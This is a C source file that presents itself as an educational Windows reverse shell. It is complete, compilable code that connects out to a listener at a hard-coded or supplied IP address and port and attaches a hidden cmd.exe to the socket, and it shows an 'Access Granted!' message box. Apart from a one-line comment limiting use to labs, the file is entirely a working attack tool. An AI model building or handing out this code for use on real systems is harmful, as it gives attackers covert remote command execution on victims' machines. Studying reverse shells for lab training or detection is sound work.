/*
 * Reverse Shell - Windows educational example.
 *
 * Connects back to a listener and attaches cmd.exe stdio to the socket.
 * There is NO authentication, NO encryption and NO argument validation
 * beyond host/port parsing; use only in isolated labs you control.
 *
 * Build:  gcc -Wall -Wextra -o reverse_shell reverse_shell.c -lws2_32
 * Usage:  ./reverse_shell.exe [host] [port]   (defaults: 192.168.1.57 1234)
 */
#define WIN32_LEAN_AND_MEAN
#include <winsock2.h>
#include <ws2tcpip.h>
#include <windows.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

static int run_reverse_shell(const char *host, unsigned short port)
{
    SOCKET shell = INVALID_SOCKET;
    struct sockaddr_in shell_addr;
    WSADATA wsa;
    STARTUPINFOA si;
    PROCESS_INFORMATION pi;
    char cmd[] = "cmd.exe";
    int rc = 1;

    if (WSAStartup(MAKEWORD(2, 2), &wsa) != 0) {
        fprintf(stderr, "[-] WSAStartup failed\n");
        return 1;
    }

    shell = WSASocketA(AF_INET, SOCK_STREAM, IPPROTO_TCP, NULL, 0, 0);
    if (shell == INVALID_SOCKET) {
        fprintf(stderr, "[-] WSASocket failed: %d\n", WSAGetLastError());
        WSACleanup();
        return 1;
    }

    memset(&shell_addr, 0, sizeof(shell_addr));
    shell_addr.sin_family = AF_INET;
    shell_addr.sin_port = htons(port);
    if (inet_pton(AF_INET, host, &shell_addr.sin_addr) != 1) {
        fprintf(stderr, "[-] invalid host: %s\n", host);
        goto cleanup;
    }

    if (WSAConnect(shell, (struct sockaddr *)&shell_addr, sizeof(shell_addr),
                   NULL, NULL, NULL, NULL) == SOCKET_ERROR) {
        fprintf(stderr, "[-] WSAConnect failed: %d\n", WSAGetLastError());
        goto cleanup;
    }

    memset(&si, 0, sizeof(si));
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESTDHANDLES | STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;
    si.hStdInput = si.hStdOutput = si.hStdError = (HANDLE)(uintptr_t)shell;

    memset(&pi, 0, sizeof(pi));
    if (!CreateProcessA(NULL, cmd, NULL, NULL, TRUE, CREATE_NO_WINDOW, NULL, NULL, &si, &pi)) {
        fprintf(stderr, "[-] CreateProcess failed: %lu\n", (unsigned long)GetLastError());
        goto cleanup;
    }

    WaitForSingleObject(pi.hProcess, INFINITE);
    CloseHandle(pi.hProcess);
    CloseHandle(pi.hThread);
    rc = 0;

cleanup:
    closesocket(shell);
    WSACleanup();
    return rc;
}

int main(int argc, char **argv)
{
    const char *host = "192.168.1.57";
    unsigned short port = 1234;

    if (argc > 3) {
        fprintf(stderr, "usage: %s [host] [port]\n", argv[0]);
        return 1;
    }
    if (argc >= 2 && argv[1][0] != '\0') {
        host = argv[1];
    }
    if (argc >= 3) {
        char *end = NULL;
        unsigned long parsed = strtoul(argv[2], &end, 10);
        if (end == argv[2] || *end != '\0' || parsed == 0 || parsed > 65535) {
            fprintf(stderr, "invalid port: %s\n", argv[2]);
            return 1;
        }
        port = (unsigned short)parsed;
    }

    MessageBoxA(NULL,
                "Reverse Shell Opened in Target Machine",
                "Access Granted!",
                MB_OK | MB_ICONERROR);
    return run_reverse_shell(host, port);
}
